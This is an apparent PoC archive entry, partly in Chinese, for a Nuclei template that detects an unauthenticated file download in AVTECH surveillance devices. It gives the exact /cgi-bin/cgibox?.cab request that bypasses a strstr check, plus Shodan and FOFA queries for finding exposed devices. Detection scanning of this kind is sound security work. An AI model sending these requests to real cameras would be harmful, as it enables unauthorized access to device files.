---
title: 'avtech-unauth-file-download: AVTECH Video Surveillance Product - Unauthenticated File Download'
cve: ''
severity: 高危
type: ''
vendor: ''
product: AVTECH Video Surveillance Product
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/avtech/avtech-unauth-file-download.yaml
biupoc_url: https://poc.biu.life/ti/YMd_z1i6GO6vlYQXbYCpnPfgJf14W0Gf9IiN6g1Vc4PnFGwBV0RThEf7Gd6FD6p1wJULRJyfq2PTmfG8F3QsJRrjKPJZvM0SF8YdI65oUeevmMM_-OoZC1_zPsCopgwk_5gNYnXHGiYY1g
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/avtech/avtech-unauth-file-download.yaml
- https://www.exploit-db.com/exploits/40500
- https://www.tenable.com/plugins/nessus/104102
- https://s4e.io/tools/avtech-video-surveillance-product-unauthenticated-file-download-vulnerability-detection-scanner
- https://www.search-lab.hu/advisories/126-AVTech-devices-multiple-vulnerabilities
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/avtech/avtech-unauth-file-download.yaml
---

# avtech-unauth-file-download: AVTECH Video Surveillance Product - Unauthenticated File Download

> 数据来源：[BiuPoC](https://poc.biu.life/ti/YMd_z1i6GO6vlYQXbYCpnPfgJf14W0Gf9IiN6g1Vc4PnFGwBV0RThEf7Gd6FD6p1wJULRJyfq2PTmfG8F3QsJRrjKPJZvM0SF8YdI65oUeevmMM_-OoZC1_zPsCopgwk_5gNYnXHGiYY1g) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：AVTECH Video Surveillance Product
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

AVTECH video surveillance products unauthenticated file download from web root through /cgi-bin/cgibox, Since the .cab string is verified by the strstr method, the file download can be realized by adding ?.cab at the end of the file name.

## PoC

```yaml
id: avtech-unauth-file-download

info:
  name: AVTECH Video Surveillance Product - Unauthenticated File Download
  author: ritikchaddha
  severity: high
  description: |
    AVTECH video surveillance products unauthenticated file download from web root through /cgi-bin/cgibox, Since the .cab string is verified by the strstr method, the file download can be realized by adding ?.cab at the end of the file name.
  metadata:
    verified: true
    max-request: 2
    shodan-query: title:"login" product:"Avtech"
    fofa-query: app="AVTECH-视频监控"
  tags: exposure,avtech,unauth,download,iot,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/cgi-bin/cgibox?.cab"
      - "{{BaseURL}}/cgi-bin/cgibox?/nobody"

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'ELF'
          - 'ddns_avtech_final'
        condition: and

      - type: word
        part: header
        words:
          - text/plain

      - type: status
        status:
          - 200
# digest: 4a0a004730450220672d659c96f3134ac75bc53557b95c01faa67cefd84634fb188c354f566778f5022100f9cbd58ce4e9115544423428538a46ee548ad0c60456f25eb301c898ce71cda4:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_avtech-unauth-file-download-avtech-video-surveillance-product-unauthenticated-file-downloa.yaml`](../../pocs/2025/2025_avtech-unauth-file-download-avtech-video-surveillance-product-unauthenticated-file-downloa.yaml)


## 参考链接

- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/avtech/avtech-unauth-file-download.yaml
- https://www.exploit-db.com/exploits/40500
- https://www.tenable.com/plugins/nessus/104102
- https://s4e.io/tools/avtech-video-surveillance-product-unauthenticated-file-download-vulnerability-detection-scanner
- https://www.search-lab.hu/advisories/126-AVTech-devices-multiple-vulnerabilities
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/avtech/avtech-unauth-file-download.yaml
